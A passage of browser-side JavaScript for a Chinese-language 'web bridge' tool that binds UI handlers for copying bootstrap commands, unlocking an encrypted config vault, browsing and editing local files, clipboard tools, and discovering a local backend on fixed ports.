      toast(ok ? "📋 命令已复制！正在自动等待本地后端上线接管..." : "请手动复制框内命令；已开启自动监听", 3600);
      startWatch();
    };
  }
  const copyOnlyBtn = rootEl.querySelector("#wbm-copy-only");
  if (copyOnlyBtn) {
    copyOnlyBtn.onclick = async () => {
      const ok = await copySafe(buildStage1Commands()[bootOsTab] || "");
      toast(ok ? "✅ 已复制 Mini 引导命令" : "复制失败");
    };
  }
  const stopWBtn = rootEl.querySelector("#wbm-stop-watch");
  if (stopWBtn) stopWBtn.onclick = () => stopWatch();

  const vaultBtn = rootEl.querySelector("#wbm-vault-unlock");
  if (vaultBtn) {
    vaultBtn.onclick = async () => {
      const passEl = rootEl.querySelector("#wbm-vault-pass");
      const pass = passEl ? passEl.value.trim() : "";
      if (!pass) return toast("请输入保险箱主口令");
      vaultStatus = { unlocked: false, summary: "", error: "" };
      try {
        // Lazy-load vault.js ONLY when requested!
        const mod = await import("./core/vault.js");
        const vUrl = (runtime.baseRoot || "./") + "config/vault.enc.json?_t=" + Date.now();
        const vr = await fetch(vUrl, { cache: "no-store" });
        if (!vr.ok) throw new Error("未找到 config/vault.enc.json");
        const vObj = await vr.json();
        const plain = await mod.decryptVaultPayload(vObj, pass);
        mod.setSessionVaultPass(pass);
        const dpCopy = { ...(plain.deployProfile || {}) };
        if (dpCopy.sshClientPrivateKey) {
          mod.setSessionSshClientKey(dpCopy.sshClientPrivateKey, dpCopy.sshClientPublicKey || "");
          delete dpCopy.sshClientPrivateKey;
        }
        const curSaved = (() => { try { return JSON.parse(localStorage.getItem("web_bridge_v3_state") || "{}"); } catch (_) { return {}; } })();
        const merged = {
          ...curSaved,
          deployProfile: { ...(curSaved.deployProfile || {}), ...dpCopy },
          selectedSoftwareIds: Array.isArray(plain.selectedSoftwareIds) ? plain.selectedSoftwareIds : curSaved.selectedSoftwareIds,
          ignitionConfig: { ...(curSaved.ignitionConfig || {}), ...(plain.ignitionConfig || {}) }
        };
        localStorage.setItem("web_bridge_v3_state", JSON.stringify(merged));
        vaultStatus = {
          unlocked: true,
          summary: `✅ 解锁成功！已写入本机配置（含 ${dpCopy.tsAuthKey ? "Tailscale AuthKey + " : ""}${plain.deployProfile && plain.deployProfile.sshClientPrivateKey ? "反向隧道专用私钥(仅内存) + " : ""}SSH 公钥与装机蓝图），接入后端后自动生效。`,
          error: ""
        };
        toast("🔓 密文保险箱已解锁");
      } catch (err) {
        vaultStatus = { unlocked: false, summary: "", error: "解锁失败：" + err.message };
      }
      render();
    };
  }

  // Files tab events
  rootEl.querySelectorAll("[data-copy-str]").forEach((btn) => {
    btn.onclick = async () => {
      const s = btn.getAttribute("data-copy-str");
      const ok = await copySafe(s);
      toast(ok ? `✅ 已复制 ${s}，粘贴到浏览器地址栏回车即可` : "复制失败");
    };
  });
  const openDirBtn = rootEl.querySelector("#wbm-fs-open-dir");
  if (openDirBtn) {
    openDirBtn.onclick = async () => {
      try {
        const h = await window.showDirectoryPicker({ mode: "readwrite" });
        await loadDirHandle(h, h.name, false);
      } catch (err) {
        if (err && err.name !== "AbortError") toast("打开目录失败: " + err.message, 3200);
      }
    };
  }
  const openFileBtn = rootEl.querySelector("#wbm-fs-open-file");
  if (openFileBtn) {
    openFileBtn.onclick = async () => {
      try {
        const [h] = await window.showOpenFilePicker();
        if (!h) return;
        const f = await h.getFile();
        fsSourceLabel = "单文件直开 (支持原位保存)";
        fsDirHandle = null;
        fsDirStack = [];
        fsEntries = [{ name: h.name, kind: "file", size: f.size, handle: h, writable: true }];
        await openSelectedFile(fsEntries[0]);
      } catch (err) {
        if (err && err.name !== "AbortError") toast("打开文件失败: " + err.message, 3200);
      }
    };
  }
  const inFiles = rootEl.querySelector("#wbm-fs-input-files");
  if (inFiles) inFiles.onchange = () => { if (inFiles.files && inFiles.files.length) importFileList(inFiles.files); };
  const inDir = rootEl.querySelector("#wbm-fs-input-dir");
  if (inDir) inDir.onchange = () => { if (inDir.files && inDir.files.length) importFileList(inDir.files); };
  const opfsBtn = rootEl.querySelector("#wbm-fs-opfs");
  if (opfsBtn) opfsBtn.onclick = () => openOpfsWorkspace();

  const dropEl = rootEl.querySelector("#wbm-fs-drop");
  if (dropEl) {
    dropEl.ondragover = (e) => { e.preventDefault(); dropEl.classList.add("over"); };
    dropEl.ondragleave = () => dropEl.classList.remove("over");
    dropEl.ondrop = (e) => {
      e.preventDefault();
      dropEl.classList.remove("over");
      if (e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files.length) {
        importFileList(e.dataTransfer.files, `拖拽导入 ${e.dataTransfer.files.length} 个文件`);
      }
    };
  }

  const upBtn = rootEl.querySelector("#wbm-fs-up");
  if (upBtn && fsDirStack.length > 1) {
    upBtn.onclick = async () => {
      fsDirStack.pop();
      const top = fsDirStack[fsDirStack.length - 1];
      if (top) await loadDirHandle(top.handle, top.name, true);
    };
  }
  const newBtn = rootEl.querySelector("#wbm-fs-new");
  if (newBtn && fsDirHandle) {
    newBtn.onclick = async () => {
      const name = prompt("新建文件名（如 notes.txt / test.ps1）:", "note.txt");
      if (!name || !name.trim()) return;
      try {
        const fh = await fsDirHandle.getFileHandle(name.trim(), { create: true });
        const w = await fh.createWritable();
        await w.write("");
        await w.close();
        toast(`✅ 已创建 ${name.trim()}`);
        if (opfsMode) await openOpfsWorkspace();
        else await loadDirHandle(fsDirHandle, fsSourceLabel, true);
      } catch (err) {
        toast("创建失败: " + err.message, 3200);
      }
    };
  }

  rootEl.querySelectorAll("[data-fs-idx]").forEach((row) => {
    row.onclick = () => {
      const entry = fsEntries[Number(row.getAttribute("data-fs-idx"))];
      if (entry) openSelectedFile(entry);
    };
  });
  const saveBtn = rootEl.querySelector("#wbm-fs-save");
  if (saveBtn) saveBtn.onclick = () => saveCurrentFile();
  const copyFileBtn = rootEl.querySelector("#wbm-fs-copy-content");
  if (copyFileBtn) {
    copyFileBtn.onclick = async () => {
      const ed = rootEl.querySelector("#wbm-file-editor");
      const ok = await copySafe(ed ? ed.value : (fsSelected && fsSelected.content) || "");
      toast(ok ? "✅ 已复制文件全文" : "复制失败");
    };
  }

  // Offline tools events
  const toolInEl = rootEl.querySelector("#wbm-tool-in");
  if (toolInEl) toolInEl.addEventListener("input", () => { toolInput = toolInEl.value; });
  rootEl.querySelectorAll("[data-tool]").forEach((btn) => {
    btn.onclick = () => runTool(btn.getAttribute("data-tool"));
  });
  const toolCopyBtn = rootEl.querySelector("#wbm-tool-copy");
  if (toolCopyBtn) {
    toolCopyBtn.onclick = async () => {
      const ok = await copySafe(toolOutput);
      toast(ok ? "✅ 已复制结果" : "复制失败");
    };
  }
  const clipReadBtn = rootEl.querySelector("#wbm-tool-read-clip");
  if (clipReadBtn) {
    clipReadBtn.onclick = async () => {
      if (!navigator.clipboard || !navigator.clipboard.readText) {
        return toast("当前浏览器不支持直接读取剪贴板，请直接按 Ctrl+V 粘贴到输入框");
      }
      try {
        toolInput = await navigator.clipboard.readText();
        render();
        toast("✅ 已读取剪贴板内容");
      } catch (err) {
        toast("读取剪贴板被拒: " + err.message, 3000);
      }
    };
  }

  // Protocol Lab events (Stage 0 pure-browser protocol trigger)
  if (activeTab === "protocol") bindProtocolEvents();
}

// ── Boot Stage 0 Mini ───────────────────────────────────────────────────────
injectMiniStyles();
render();

if (navigator.storage && typeof navigator.storage.estimate === "function") {
  navigator.storage.estimate().then((est) => {
    if (isMiniInactive()) return;
    if (est && est.quota) {
      storageQuotaText = `已用 ${fmtBytes(est.usage || 0)} / 可用 ${fmtBytes(est.quota)}`;
      render();
    }
  }).catch(() => {});
}

// Run Stage 0 sequential backend discovery (:18999 -> :18998 -> :59997 -> stay in Stage 0);
// mirror speed probe is deferred inside runStage0DiscoverySequence() until :18999 is not already online
// so an immediate upgrade to Full WebOS never races with async Stage 0 renders!
runStage0DiscoverySequence();
